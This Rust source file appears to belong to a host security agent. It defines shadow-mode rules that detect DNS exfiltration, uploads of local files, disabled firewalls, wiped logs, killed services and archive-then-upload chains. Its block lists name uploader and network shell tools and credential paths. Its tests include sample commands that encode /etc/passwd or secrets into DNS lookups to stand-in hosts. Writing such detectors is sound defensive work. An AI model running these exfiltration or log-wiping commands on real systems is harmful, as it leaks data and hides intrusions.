//! 0.9.17, package R (plan coverage 12.12.2026): six further command rules and the archive chain. They run in a trial
//! phase on the central server (`rule_shadow`, migration 2026_12_13_000170) – nothing is blocked, nothing is stopped.
//!
//! - `dns_exfil`        – dig/nslookup/host/drill with data encoded into the queried name (T1048)
//! - `file_upload`      – curl/wget uploads one of the host's own files to an external host (T1048.002)
//! - `protection_off`   – firewall/MAC switched off or opened in ways the older rule does not know (T1686)
//! - `traces_wiped`     – shred/wipe/srm or truncation of system logs and history files (T1070.004)
//! - `service_killed`   – database, backup or scheduler process killed by hand (T1489)
//! - `archive_chain`    – sensitive data packed into a temporary/web folder and then sent away (T1560.001 → T1048)
//!
//! Design: pure functions over the command line (no regular expressions – no compiled programs, no per-thread caches),
//! no file access except reading `/proc/<pid>/comm` of a process a `kill` names and the link of stdin of an uploader.
//! They are evaluated only when no older rule matched the process, so no existing detection changes.
//! Order of the checks in `on_exec`: package management and the agent itself are exempt (caller).

use std::collections::VecDeque;
use std::sync::Mutex;
use std::time::{Duration, Instant};

fn base(s: &str) -> &str {
    s.rsplit('/').next().unwrap_or(s)
}

/// Wrappers that only start another program (their own options are skipped)
const WRAP: &[&str] = &["sudo", "doas", "nohup", "env", "time", "nice", "ionice", "exec", "command", "setsid", "stdbuf", "timeout", "sh", "bash", "dash", "zsh", "ksh", "ash", "busybox", "xargs"];
/// Options of the wrappers that take a value
const WRAP_VAL: &[&str] = &["-u", "-g", "-n", "-p", "-C", "-D", "-h", "-r", "-t", "-U", "-N", "--user", "--group"];

/// One simple command: program (base name) and its arguments, quotes trimmed
pub struct Cmd {
    pub prog: String,
    pub args: Vec<String>,
}

/// Simple commands of a command line (split at `; & | ( ) `` and newlines); a wrapper (`sudo`, `nohup`, `bash -c`, `env X=1`)
/// is skipped. Not a shell parser – it only has to find the program and its words.
pub fn commands(cmdline: &str) -> Vec<Cmd> {
    let mut out = Vec::new();
    for seg in cmdline.split([';', '&', '|', '\n', '(', ')', '`']) {
        let w: Vec<&str> = seg.split_whitespace().map(|x| x.trim_matches(['\'', '"'])).filter(|x| !x.is_empty()).collect();
        let mut i = 0;
        while i < w.len() {
            let b = base(w[i]);
            if WRAP.contains(&b) {
                i += 1;
                while i < w.len() && w[i].starts_with('-') {
                    let opt = w[i];
                    i += 1;
                    if WRAP_VAL.contains(&opt) && i < w.len() {
                        i += 1;
                    }
                }
                if b == "timeout" && i < w.len() && w[i].chars().next().is_some_and(|c| c.is_ascii_digit()) {
                    i += 1;
                }
                continue;
            }
            if w[i].contains('=') && !w[i].starts_with('/') && !w[i].starts_with('-') && !w[i].contains("://") {
                i += 1;
                continue;
            }
            break;
        }
        if i < w.len() {
            out.push(Cmd { prog: base(w[i]).to_string(), args: w[i + 1..].iter().map(|s| s.to_string()).collect() });
        }
    }
    out
}

// ---------------------------------------------------------------------------------------------------------------
// R1 – DNS exfiltration (T1048): data encoded into the name that is asked for
// ---------------------------------------------------------------------------------------------------------------

const DNS_TOOLS: &[&str] = &["dig", "nslookup", "host", "drill", "kdig", "resolvectl"];
const ENCODERS: &[&str] = &["base64", "base32", "basenc", "xxd", "hexdump", "od ", "openssl enc"];

fn is_hex(s: &str) -> bool {
    !s.is_empty() && s.chars().all(|c| c.is_ascii_hexdigit())
}

/// A DNS label that carries encoded data: base64/base32/hex text without a word structure. At least 28 characters, or 20 with
/// a base64 character (`=`, `+`, `/`); lower-case-only words (long host names) and hash lookups (a pure hex label of 32, 40 or
/// 64 characters, e.g. `<sha1>.malware.hash.cymru.com`) are not encoded data.
fn encoded_label(l: &str) -> bool {
    let l = l.trim_matches(['\'', '"']);
    if l.len() < 20 || !l.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '=' | '+' | '/' | '_')) {
        return false;
    }
    let b64 = l.contains(['=', '+', '/']);
    if l.len() < 28 && !b64 {
        return false;
    }
    if is_hex(l) && matches!(l.len(), 32 | 40 | 64) {
        return false;
    }
    // a word-like label (only lower-case letters) is a host name, not data
    b64 || l.chars().any(|c| c.is_ascii_digit() || c.is_ascii_uppercase())
}

fn is_ip(s: &str) -> bool {
    s.parse::<std::net::IpAddr>().is_ok()
}

/// Returns what was found. Two forms: (1) the process itself – the shell already put the encoded text into the name
/// (`dig @8.8.8.8 -p 53 dGhpcyBpcyBhIHNlY3JldCBpbmZvCg==.google.com`); (2) the command line of a shell that still holds the
/// command substitution (`dig $(… | base64).example.com`, `nslookup \`xxd -p f\`.x.example`).
pub fn dns_exfil(cmdline: &str) -> Option<&'static str> {
    for c in commands(cmdline) {
        if !DNS_TOOLS.contains(&c.prog.as_str()) {
            continue;
        }
        for a in &c.args {
            if a.starts_with(['-', '@', '+']) || is_ip(a) {
                continue;
            }
            let name = a.trim_end_matches('.');
            if name.split('.').any(encoded_label) {
                return Some("encoded data in the queried DNS name");
            }
        }
    }
    // form (2): a DNS tool is started, the line holds a command substitution and an encoder
    let lower = cmdline.to_ascii_lowercase();
    let subst = lower.contains("$(") || lower.contains('`');
    if subst && ENCODERS.iter().any(|e| lower.contains(e)) && commands(cmdline).iter().any(|c| DNS_TOOLS.contains(&c.prog.as_str()) && c.prog != "resolvectl") {
        return Some("command substitution with encoding inside a DNS lookup");
    }
    None
}

// ---------------------------------------------------------------------------------------------------------------
// R2 – upload of the host's own files to an external host (T1048.002)
// ---------------------------------------------------------------------------------------------------------------

/// Host part of a URL (lower case); None for non-URLs
fn url_host(u: &str) -> Option<String> {
    let rest = u.split_once("://")?.1;
    let auth = rest.split(['/', '?', '#']).next().unwrap_or("");
    let auth = auth.rsplit_once('@').map(|x| x.1).unwrap_or(auth);
    let host = if let Some(v6) = auth.strip_prefix('[') { v6.split(']').next().unwrap_or("") } else { auth.split(':').next().unwrap_or("") };
    (!host.is_empty()).then(|| host.to_ascii_lowercase())
}

/// Not a destination outside the own network: loopback, private ranges, link-local, single-label and internal names
pub fn internal_host(h: &str) -> bool {
    if let Ok(ip) = h.parse::<std::net::IpAddr>() {
        return match ip {
            std::net::IpAddr::V4(v) => {
                let o = v.octets();
                v.is_loopback() || v.is_private() || v.is_link_local() || v.is_unspecified() || (o[0] == 100 && (64..128).contains(&o[1]))
            }
            std::net::IpAddr::V6(v) => {
                let s = v.segments();
                v.is_loopback() || v.is_unspecified() || (s[0] & 0xfe00) == 0xfc00 || (s[0] & 0xffc0) == 0xfe80
            }
        };
    }
    !h.contains('.')
        || ["localhost", "local", "lan", "internal", "localdomain", "home.arpa", "intranet", "corp", "test", "invalid"].iter().any(|s| h == *s || h.ends_with(&format!(".{s}")))
}

#[derive(Debug, PartialEq, Eq)]
pub struct Upload {
    pub severity: &'static str,
    /// what is uploaded (path as written)
    pub file: String,
    pub host: String,
    pub why: &'static str,
}

const ARCHIVE_EXT: &[&str] = &[".tar", ".tgz", ".tar.gz", ".tar.bz2", ".tar.xz", ".tar.zst", ".zip", ".7z", ".rar", ".sql", ".sql.gz", ".dump", ".bak", ".db", ".sqlite", ".sqlite3", ".kdbx"];
const KEY_FILES: &[&str] = &["id_rsa", "id_ed25519", "id_ecdsa", "id_dsa", ".pem", ".key", ".p12", ".pfx", ".ppk", ".kdbx", ".keystore", ".jks"];

/// How much a file says about intent: 3 = secret, 2 = packed data/database dump/key/temporary or web folder, 1 = anything else
fn file_class(f: &str) -> u8 {
    let l = f.to_ascii_lowercase();
    if crate::behavior::secret_path(&l) || KEY_FILES.iter().any(|k| l.ends_with(k) || l.contains(&format!("/{k}"))) {
        return 3;
    }
    const DIRS: &[&str] = &["/tmp/", "/var/tmp/", "/dev/shm/", "/var/www/", "/srv/www/", "/usr/share/nginx/", "/public_html/", "/htdocs/", "/httpdocs/", "/wp-content/"];
    if ARCHIVE_EXT.iter().any(|e| l.ends_with(e)) || DIRS.iter().any(|d| l.contains(d)) || l.contains("/.") || l.starts_with("/etc/") || l.starts_with("/root/") {
        return 2;
    }
    1
}

/// `curl -T/--upload-file`, `-F name=@file`, `-d/--data/--data-binary/--json @file`, `wget --post-file/--body-file` towards a host
/// outside the own network. Severity: secret file → high; packed data, key, dump, temporary/web/hidden folder → medium; any other
/// file only with the file-transfer options (`-T`, `-F`, `--post-file`) → low; `-d @file` (API calls with JSON) needs class 2.
/// `web`: the web server or its account does it (critical for classes 2/3, high otherwise).
pub fn file_upload(cmdline: &str, web: bool) -> Option<Upload> {
    for c in commands(cmdline) {
        if c.prog != "curl" && c.prog != "wget" {
            continue;
        }
        let host = c.args.iter().filter_map(|a| url_host(a)).next();
        let Some(host) = host.filter(|h| !internal_host(h)) else { continue };
        let mut files: Vec<(String, bool)> = Vec::new(); // (file, file-transfer option)
        let a = &c.args;
        let mut i = 0;
        while i < a.len() {
            let w = a[i].as_str();
            let next = a.get(i + 1).map(|s| s.as_str());
            if c.prog == "curl" {
                match w {
                    "-T" | "--upload-file" => {
                        if let Some(n) = next {
                            files.push((n.to_string(), true));
                        }
                    }
                    "-F" | "--form" | "--form-string" => {
                        if let Some(v) = next.and_then(|n| n.split_once('=')).map(|x| x.1) {
                            if let Some(f) = v.strip_prefix('@').or_else(|| v.strip_prefix('<')) {
                                files.push((f.split(';').next().unwrap_or(f).to_string(), true));
                            }
                        }
                    }
                    "-d" | "--data" | "--data-binary" | "--data-ascii" | "--json" => {
                        if let Some(f) = next.and_then(|n| n.strip_prefix('@')) {
                            files.push((f.to_string(), false));
                        }
                    }
                    _ => {
                        if let Some(f) = w.strip_prefix("-T").filter(|f| !f.is_empty() && !w.starts_with("--")) {
                            files.push((f.to_string(), true));
                        } else if let Some(f) = w.strip_prefix("-d@").or_else(|| w.strip_prefix("--data-binary@")) {
                            files.push((f.to_string(), false));
                        }
                    }
                }
            } else {
                for opt in ["--post-file", "--body-file"] {
                    if w == opt {
                        if let Some(n) = next {
                            files.push((n.to_string(), true));
                        }
                    } else if let Some(f) = w.strip_prefix(opt).and_then(|r| r.strip_prefix('=')) {
                        files.push((f.to_string(), true));
                    }
                }
            }
            i += 1;
        }
        let best = files.into_iter().filter(|(f, _)| f != "-" && !f.is_empty()).map(|(f, transfer)| (file_class(&f), transfer, f)).filter(|(cl, tr, f)| *tr || *cl >= 3 || ARCHIVE_EXT.iter().any(|e| f.to_ascii_lowercase().ends_with(e))).max_by_key(|(cl, _, _)| *cl);
        if let Some((cl, _, file)) = best {
            let (severity, why) = match (cl, web) {
                (3, true) => ("critical", "a secret file is sent to an external host by the web server"),
                (3, false) => ("high", "a secret file (credentials, keys, account data) is sent to an external host"),
                (2, true) => ("critical", "packed data, a dump, a key or a file from a temporary or web folder is sent to an external host by the web server"),
                (2, false) => ("medium", "packed data, a dump, a key or a file from a temporary, hidden or web folder is sent to an external host"),
                (_, true) => ("high", "a file is sent to an external host by the web server"),
                _ => ("low", "a file is sent to an external host"),
            };
            return Some(Upload { severity, file, host, why });
        }
    }
    None
}

// ---------------------------------------------------------------------------------------------------------------
// R3 – protection switched off in ways `behavior::impairment` does not know (T1686)
// ---------------------------------------------------------------------------------------------------------------

/// (severity, what). Only forms the older rule misses: `ufw --force disable|reset`, `ufw default allow`, `iptables` with
/// `-X`, a flush of another table or chain, `-P INPUT|FORWARD ACCEPT`, `nft flush table|chain` / `nft delete …`, firewalld default
/// zone `trusted`, SysV switches (`chkconfig <name> off`, `update-rc.d <name> disable|remove`, `insserv -r`), `setenforce
/// permissive`, AppArmor teardown. Whole-service stops (`systemctl stop ufw …`, `iptables -F`, `ufw disable`) stay with the old rule.
pub fn protection_off(cmdline: &str) -> Option<(&'static str, &'static str)> {
    for c in commands(cmdline) {
        let a: Vec<&str> = c.args.iter().map(|s| s.as_str()).collect();
        let has = |x: &str| a.contains(&x);
        match c.prog.as_str() {
            "ufw" => {
                let verb = a.iter().find(|w| !w.starts_with('-')).copied();
                match verb {
                    Some("disable") | Some("reset") => return Some(("high", "ufw disabled or reset")),
                    Some("default") if a.iter().any(|w| w.eq_ignore_ascii_case("allow")) && a.iter().any(|w| matches!(*w, "incoming" | "routed" | "forward")) => {
                        return Some(("high", "ufw default policy set to allow"))
                    }
                    _ => {}
                }
            }
            "iptables" | "ip6tables" | "iptables-nft" | "ip6tables-nft" | "iptables-legacy" | "ip6tables-legacy" => {
                let policy_open = a.iter().position(|w| matches!(*w, "-P" | "--policy")).is_some_and(|i| {
                    a.get(i + 1).is_some_and(|ch| matches!(*ch, "INPUT" | "FORWARD")) && a.get(i + 2).is_some_and(|t| *t == "ACCEPT")
                });
                if policy_open {
                    return Some(("medium", "firewall default policy opened (ACCEPT)"));
                }
                if has("-X") || has("--delete-chain") {
                    return Some(("medium", "firewall chains deleted"));
                }
                if has("-F") || has("--flush") {
                    return Some(("medium", "firewall rules flushed"));
                }
            }
            "nft" => {
                let n: Vec<String> = a.iter().map(|s| s.to_ascii_lowercase()).collect();
                if n.first().is_some_and(|v| v == "flush") && n.get(1).is_some_and(|k| k == "table" || k == "chain") {
                    return Some(("medium", "nftables table or chain flushed"));
                }
                if n.first().is_some_and(|v| v == "delete") && n.get(1).is_some_and(|k| k == "table" || k == "chain" || k == "rule") {
                    return Some(("medium", "nftables table, chain or rule deleted"));
                }
            }
            "firewall-cmd" => {
                if a.iter().any(|w| *w == "--set-default-zone=trusted") || (has("--set-default-zone") && a.contains(&"trusted")) {
                    return Some(("medium", "firewalld default zone set to trusted"));
                }
            }
            "chkconfig" => {
                if a.len() >= 2 && a.iter().skip(1).any(|w| *w == "off") && crate::guards::target().is_match(a[0]) {
                    return Some(("high", "protection service removed from autostart (chkconfig)"));
                }
            }
            "update-rc.d" => {
                if a.iter().any(|w| matches!(*w, "disable" | "remove")) && a.first().is_some_and(|n| crate::guards::target().is_match(n)) {
                    return Some(("high", "protection service removed from autostart (update-rc.d)"));
                }
            }
            "insserv" => {
                if (has("-r") || has("--remove")) && a.iter().any(|n| crate::guards::target().is_match(n)) {
                    return Some(("high", "protection service removed from autostart (insserv)"));
                }
            }
            "setenforce" => {
                if a.first().is_some_and(|m| m.eq_ignore_ascii_case("permissive")) {
                    return Some(("medium", "SELinux set to permissive"));
                }
            }
            "aa-teardown" => return Some(("high", "AppArmor profiles unloaded")),
            "aa-disable" => return Some(("medium", "AppArmor profile disabled")),
            "apparmor_parser" if a.iter().any(|w| *w == "-R" || *w == "--remove") => return Some(("medium", "AppArmor profile removed")),
            _ => {}
        }
    }
    None
}

// ---------------------------------------------------------------------------------------------------------------
// R5 – covering tracks (T1070.004)
// ---------------------------------------------------------------------------------------------------------------

/// System logs and history files whose destruction hides what happened (not application logs, not web access logs)
pub fn trace_path(p: &str) -> bool {
    let l = p.trim_matches(['\'', '"']).to_ascii_lowercase();
    const LOGS: &[&str] = &["/var/log/wtmp", "/var/log/btmp", "/var/log/lastlog", "/var/log/faillog", "/var/log/tallylog", "/var/log/auth.log", "/var/log/secure", "/var/log/syslog",
        "/var/log/messages", "/var/log/kern.log", "/var/log/sudo.log", "/var/log/audit/", "/var/log/journal", "/run/log/journal", "/var/run/utmp", "/run/utmp", "/var/log/cron", "/var/log/maillog"];
    LOGS.iter().any(|x| l == *x || l.strip_prefix(x).is_some_and(|r| r.starts_with('.') || r.starts_with('/')) || (x.ends_with('/') && l.starts_with(x)))
        || l.ends_with("_history") || l.ends_with("/.lesshst") || l.ends_with("/.viminfo")
}

/// the rule `traces_wiped` looks at this many bytes of a command line
const TRACES_MAX_LEN: usize = 1024;
/// at most this many redirections per command line are examined
const TRACES_MAX_REDIRECTS: usize = 16;

/// `s` cut to at most `max` bytes (at a character boundary)
fn cap_str(s: &str, max: usize) -> &str {
    if s.len() <= max {
        return s;
    }
    let mut n = max;
    while !s.is_char_boundary(n) {
        n -= 1;
    }
    &s[..n]
}

/// (severity, what). `shred|wipe|srm` or truncation (`truncate -s 0`, `> file`, `cat /dev/null > file`, `dd if=/dev/null of=file`,
/// `cp /dev/null file`) of a system log or history file → high. `shred -u/-z`, `srm`, `wipe` on any other file → low (a file is
/// removed beyond recovery; the plain `shred` of a device belongs to `disk_wipe`).
pub fn traces_wiped(cmdline: &str) -> Option<(&'static str, &'static str)> {
    // bounded work: a command line of 2 000 characters made of redirections cost milliseconds per exec (review 0.9.17, M5);
    // the rule looks at the first 1 024 bytes only
    let cmdline = cap_str(cmdline, TRACES_MAX_LEN);
    for c in commands(cmdline) {
        let files: Vec<&str> = c.args.iter().map(|s| s.as_str()).filter(|w| !w.starts_with('-')).collect();
        match c.prog.as_str() {
            "shred" | "wipe" | "srm" | "sdelete" => {
                if files.iter().any(|f| trace_path(f)) {
                    return Some(("high", "log or history file destroyed with a secure-delete tool"));
                }
                let remove = c.args.iter().any(|w| matches!(w.as_str(), "-u" | "-z" | "--remove" | "--zero") || (w.starts_with('-') && !w.starts_with("--") && (w.contains('u') || w.contains('z'))));
                let device = files.iter().all(|f| f.starts_with("/dev/"));
                if (remove || c.prog != "shred") && !files.is_empty() && !device {
                    return Some(("low", "file removed beyond recovery with a secure-delete tool"));
                }
            }
            "truncate" => {
                let zero = c.args.iter().any(|w| matches!(w.as_str(), "-s0" | "--size=0")) || c.args.windows(2).any(|p| matches!(p[0].as_str(), "-s" | "--size") && p[1] == "0");
                if zero && files.iter().any(|f| trace_path(f)) {
                    return Some(("high", "log or history file emptied (truncate)"));
                }
            }
            "cp" | "cat" => {
                // `cp /dev/null <log>`
                if c.prog == "cp" && c.args.first().is_some_and(|f| f == "/dev/null") && files.iter().skip(1).any(|f| trace_path(f)) {
                    return Some(("high", "log or history file overwritten with /dev/null"));
                }
            }
            "dd" => {
                let of = c.args.iter().find_map(|w| w.strip_prefix("of="));
                if c.args.iter().any(|w| w == "if=/dev/null" || w == "if=/dev/zero") && of.is_some_and(trace_path) {
                    return Some(("high", "log or history file overwritten (dd)"));
                }
            }
            _ => {}
        }
    }
    // shell redirection that empties a file: `> /var/log/auth.log`, `: > file`, `cat /dev/null > file`, `echo -n > file`
    let b = cmdline.as_bytes();
    let mut seen = 0;
    for (i, ch) in cmdline.char_indices() {
        if ch != '>' {
            continue;
        }
        seen += 1;
        if seen > TRACES_MAX_REDIRECTS {
            break;
        }
        let prev = if i > 0 { b[i - 1] } else { b' ' };
        let next = b.get(i + 1).copied().unwrap_or(b' ');
        if prev == b'>' || next == b'>' || next == b'&' || prev == b'&' || prev.is_ascii_digit() {
            continue;
        }
        let target = cmdline[i + 1..].split_whitespace().next().unwrap_or("");
        if trace_path(target) {
            // only when the left side prints nothing meaningful (empty, `:`, `true`, `echo`, `cat /dev/null`)
            let left = cmdline[..i].rsplit([';', '&', '|', '\n']).next().unwrap_or("");
            let lc = commands(left);
            let empty_source = match lc.first() {
                None => true,
                Some(c) => matches!(c.prog.as_str(), ":" | "true" | "echo" | "printf") || (c.prog == "cat" && c.args.first().is_some_and(|w| w == "/dev/null")),
            };
            if empty_source {
                return Some(("high", "log or history file emptied by redirection"));
            }
        }
    }
    None
}

// ---------------------------------------------------------------------------------------------------------------
// R6 – database, backup or scheduler process killed by hand (T1489)
// ---------------------------------------------------------------------------------------------------------------

/// Process names (kernel `comm`, 15 characters) of databases, backup programs and scheduler daemons
const SERVICES: &[(&str, &str)] = &[
    ("mysqld", "database"), ("mariadbd", "database"), ("mysqld_safe", "database"), ("postgres", "database"), ("postmaster", "database"), ("mongod", "database"),
    ("mongos", "database"), ("redis-server", "database"), ("sqlservr", "database"), ("influxd", "database"), ("clickhouse-serv", "database"), ("cockroach", "database"),
    ("restic", "backup"), ("borg", "backup"), ("rsnapshot", "backup"), ("duplicity", "backup"), ("bacula-fd", "backup"), ("bacula-sd", "backup"), ("bacula-dir", "backup"),
    ("bareos-fd", "backup"), ("bareos-sd", "backup"), ("bareos-dir", "backup"), ("amandad", "backup"), ("urbackupclient", "backup"), ("urbackupclientb", "backup"),
    ("rclone", "backup"), ("veeamservice", "backup"), ("proxmox-backup-", "backup"), ("cron", "scheduler"), ("crond", "scheduler"), ("anacron", "scheduler"), ("atd", "scheduler"),
];

fn service_class(name: &str) -> Option<&'static str> {
    let n = name.trim_matches(['\'', '"', '*']);
    SERVICES.iter().find(|(s, _)| *s == n || (n.len() >= 6 && s.starts_with(n) && n.len() >= s.len().min(15) - 1)).map(|(_, k)| *k)
}

/// A signal that only asks for a reload/re-open (not a stop)
fn reload_signal(s: &str) -> bool {
    let u = s.trim_start_matches('-').trim_start_matches("SIG").to_ascii_uppercase();
    matches!(u.as_str(), "HUP" | "1" | "USR1" | "10" | "USR2" | "12" | "CONT" | "WINCH" | "0")
}

/// `killall|pkill [-signal] <name>` and `kill <pid>… | kill $(pidof|pgrep <name>)`. A reload signal is no stop. `comm_of` resolves a
/// process id to its name (`/proc/<pid>/comm`) – the shell builtin `kill` never starts a process, but `sudo kill 1234` and
/// `/bin/kill 1234` do, and the shell has already replaced `$(pgrep mysqld)` by numbers. Returns (name, kind).
pub fn service_killed(cmdline: &str, comm_of: &dyn Fn(u32) -> Option<String>) -> Option<(String, &'static str)> {
    for c in commands(cmdline) {
        match c.prog.as_str() {
            "killall" | "pkill" | "kill" => {}
            _ => continue,
        }
        let mut signal_ok = true;
        let mut targets: Vec<&str> = Vec::new();
        let mut i = 0;
        while i < c.args.len() {
            let a = c.args[i].as_str();
            if a == "-s" || a == "--signal" {
                if let Some(s) = c.args.get(i + 1) {
                    signal_ok &= !reload_signal(s);
                }
                i += 2;
                continue;
            }
            if let Some(s) = a.strip_prefix("--signal=") {
                signal_ok &= !reload_signal(s);
            } else if a.starts_with('-') && a.len() > 1 && a != "--" {
                // `-9`, `-KILL`, `-SIGTERM`; other options (`-f`, `-x`, `-e`, `-u user`) carry no signal
                let s = &a[1..];
                if s.chars().all(|ch| ch.is_ascii_digit()) || s.starts_with("SIG") || matches!(s, "KILL" | "TERM" | "INT" | "HUP" | "QUIT" | "STOP" | "USR1" | "USR2" | "CONT") {
                    signal_ok &= !reload_signal(s);
                }
                if matches!(a, "-u" | "-U" | "-g" | "-G" | "-t" | "-P" | "-n" | "-o" | "-c") {
                    i += 1; // option value
                }
            } else {
                targets.push(a);
            }
            i += 1;
        }
        if !signal_ok {
            continue;
        }
        if c.prog == "kill" {
            for t in targets.iter().take(8) {
                if let Some(name) = t.parse::<u32>().ok().filter(|p| *p > 1).and_then(comm_of) {
                    if let Some(k) = service_class(&name) {
                        return Some((name, k));
                    }
                }
            }
        } else {
            for t in targets {
                if let Some(k) = service_class(t) {
                    return Some((t.trim_matches(['\'', '"']).to_string(), k));
                }
            }
        }
    }
    // text of a shell that still holds the command substitution: `kill -9 $(pidof mysqld)`, `kill \`pgrep -f restic\``
    let l = cmdline.to_ascii_lowercase();
    for lookup in ["$(pidof ", "$(pgrep ", "`pidof ", "`pgrep "] {
        let mut from = 0;
        while let Some(p) = l[from..].find(lookup) {
            let at = from + p;
            from = at + lookup.len();
            if !l[..at].contains("kill") {
                continue;
            }
            let after = &cmdline[from..];
            let name = after.split(|ch: char| ch.is_whitespace() || matches!(ch, ')' | '`')).find(|w| !w.starts_with('-') && !w.is_empty());
            if let Some((n, k)) = name.and_then(|n| service_class(n).map(|k| (n, k))) {
                let before = &l[..at];
                let last_kill = before.rfind("kill").unwrap_or(0);
                if !reload_signal(before[last_kill..].split_whitespace().find(|w| w.starts_with('-') && w.len() > 1).unwrap_or("")) {
                    return Some((n.trim_matches(['\'', '"']).to_string(), k));
                }
            }
        }
    }
    None
}

/// Name of a process from `/proc/<pid>/comm` (first line); None if it is gone
pub fn proc_comm(pid: u32) -> Option<String> {
    let s = std::fs::read_to_string(format!("/proc/{pid}/comm")).ok()?;
    let s = s.lines().next()?.trim().to_string();
    (!s.is_empty()).then_some(s)
}

// ---------------------------------------------------------------------------------------------------------------
// R7 – archive chain (T1560.001 → T1048): sensitive data packed into a temporary or web folder and then sent away
// ---------------------------------------------------------------------------------------------------------------

/// Wider than `behavior::sensitive_archive`: whole home/root folders, SSH/TLS/GnuPG/cloud configuration, database folders and dumps
fn chain_sensitive(input: &str) -> bool {
    let l = input.trim_matches(['\'', '"']).to_ascii_lowercase();
    if crate::behavior::secret_path(&l) {
        return true;
    }
    let t = l.trim_end_matches('/');
    matches!(t, "/home" | "/root" | "~" | "/etc" | "/var/www" | "/srv/www" | "/var/lib/mysql" | "/var/lib/postgresql" | "/etc/ssh" | "/etc/ssl/private" | "/etc/letsencrypt")
        || (l.starts_with("/home/") && l.trim_start_matches("/home/").trim_end_matches('/').chars().all(|c| c != '/'))
        || [".ssh", ".gnupg", ".aws", ".kube/config", ".docker/config.json", ".config/gcloud", ".azure", ".password-store", "/etc/ssl/private/", "/etc/letsencrypt/", "/var/lib/mysql/", "/var/lib/postgresql/"]
            .iter()
            .any(|s| l.contains(s))
        || l.ends_with(".sql") || l.ends_with(".sql.gz") || l.ends_with(".dump") || l.ends_with("/.env")
}

/// The archive is written into a temporary folder or a folder the web server publishes
fn staging_dir(t: &str) -> bool {
    let l = t.to_ascii_lowercase();
    ["/tmp/", "/var/tmp/", "/dev/shm/", "/var/www/", "/srv/www/", "/usr/share/nginx/"].iter().any(|d| l.starts_with(d))
        || ["/public_html/", "/htdocs/", "/httpdocs/", "/wp-content/uploads/"].iter().any(|d| l.contains(d))
}

/// Output file of a packing command whose input is sensitive and whose output lies in a staging folder (path as written)
pub fn staged_archive(cmdline: &str) -> Option<String> {
    for c in commands(cmdline) {
        if !matches!(c.prog.as_str(), "tar" | "zip" | "7z" | "7za" | "7zz" | "rar" | "bsdtar") {
            continue;
        }
        let full = format!("{} {}", c.prog, c.args.join(" "));
        let Some(target) = crate::behavior::archive_target(&full) else { continue };
        let target = target.trim_matches(['\'', '"']).to_string();
        // only creating archives (`tar xzf` and `tar tzf` name an archive too)
        let create = c.prog != "tar"
            || c.args.iter().enumerate().any(|(i, a)| a == "--create" || (a.starts_with('-') && !a.starts_with("--") && a[1..].contains('c')) || (i == 0 && !a.starts_with('-') && a.contains('c')));
        if !create || !target.starts_with('/') || target.contains('$') || !staging_dir(&target) || crate::behavior::backup_archive(&full, &[]) {
            continue;
        }
        let inputs: Vec<&str> = c.args.iter().map(|s| s.as_str()).filter(|w| !w.starts_with('-') && *w != target).collect();
        if inputs.iter().any(|w| chain_sensitive(w)) {
            return Some(target);
        }
    }
    None
}

const UPLOADERS: &[&str] = &["curl", "wget", "scp", "sftp", "rsync", "ftp", "lftp", "nc", "ncat", "netcat", "socat", "rclone", "s3cmd", "aws", "mc", "gsutil", "az", "http", "httpie", "croc", "transfer"];

struct Staged {
    path: String,
    at: Instant,
}

static STAGED: Mutex<VecDeque<Staged>> = Mutex::new(VecDeque::new());
const STAGED_MAX: usize = 32;
const STAGED_TTL: Duration = Duration::from_secs(30 * 60);

/// Remember an archive that was just written into a staging folder (bounded list, 30 minutes)
pub fn remember_staged(path: &str) {
    let Ok(mut q) = STAGED.lock() else { return };
    q.retain(|s| s.at.elapsed() < STAGED_TTL && s.path != path);
    if q.len() >= STAGED_MAX {
        q.pop_front();
    }
    q.push_back(Staged { path: path.to_string(), at: Instant::now() });
}

fn staged_any() -> bool {
    STAGED.lock().map(|q| q.iter().any(|s| s.at.elapsed() < STAGED_TTL)).unwrap_or(false)
}

/// An uploader whose arguments (or standard input) name a remembered archive; returns the archive path
pub fn staged_upload(cmdline: &str, stdin_target: &dyn Fn() -> Option<String>) -> Option<String> {
    if !staged_any() {
        return None;
    }
    let cmds = commands(cmdline);
    if !cmds.iter().any(|c| UPLOADERS.contains(&c.prog.as_str())) {
        return None;
    }
    let q = STAGED.lock().ok()?;
    let stdin = stdin_target();
    for s in q.iter().filter(|s| s.at.elapsed() < STAGED_TTL) {
        let name = base(&s.path);
        let hit = cmdline.contains(&s.path) || (name.len() >= 4 && cmdline.split_whitespace().any(|w| w.split(['=', '@', '<', ':', ';', '\'', '"']).any(|p| base(p) == name))) || stdin.as_deref() == Some(s.path.as_str());
        if hit {
            return Some(s.path.clone());
        }
    }
    None
}

/// Test helper: forget all remembered archives
pub fn forget_staged() {
    if let Ok(mut q) = STAGED.lock() {
        q.clear();
    }
}

/// The remembered archives are process-wide state: tests that use them run one after the other
#[cfg(test)]
pub(crate) static TEST_LOCK: Mutex<()> = Mutex::new(());

#[cfg(test)]
mod tests {
    use super::*;

    // ---- R1 ---------------------------------------------------------------------------------------------------
    #[test]
    fn dns_exfil_atomic_and_negatives() {
        // Atomic T1048 #4 as the process sees it (the shell has replaced the command substitution)
        assert!(dns_exfil("dig @8.8.8.8 -p 53 dGhpcyBpcyBhIHNlY3JldCBpbmZvCg==.google.com").is_some());
        // ... and as the shell still holds it
        assert!(dns_exfil("bash -c dig @8.8.8.8 -p 53 $(echo \"this is a secret info\" | base64).google.com").is_some());
        assert!(dns_exfil("sh -c nslookup -type=TXT `xxd -p /etc/passwd | head -c 40`.x.example.net").is_some());
        assert!(dns_exfil("host 6e6f7420612073656372657420616c6c.exfil.example.org").is_none(), "plain hex of 32 characters is a hash-like label");
        assert!(dns_exfil("dig +short 4d5a9000030000000400ffff.b8000000000000004000.example.org").is_none());
        assert!(dns_exfil("dig +short TXT MFRGGZDFMZTWQ2LKNNWG23TPOBYXE43UOV3HJAAAAAAAAAAAAAAAAAA.t.example.org").is_some(), "base32 name");
        // everyday lookups
        for c in ["dig example.com", "dig @1.1.1.1 +short A www.example.com", "dig -x 203.0.113.9", "nslookup mail.example.org 8.8.8.8", "host -t mx example.com",
            "dig +short selector1._domainkey.example.com TXT", "dig _acme-challenge.shop.example.com TXT", "dig very-long-customer-name-for-the-shop-system.example.com",
            "dig 5f4dcc3b5aa765d61d8327deb882cf99.malware.hash.cymru.com TXT", "dig ec2-203-0-113-9.eu-central-1.compute.amazonaws.com",
            "dig internationalizationandlocalizationsupport.example.com", "echo host is up", "grep dig notes.txt", "dig $DOMAIN", "dig +short whoami.akamai.net"] {
            assert!(dns_exfil(c).is_none(), "{c}");
        }
    }

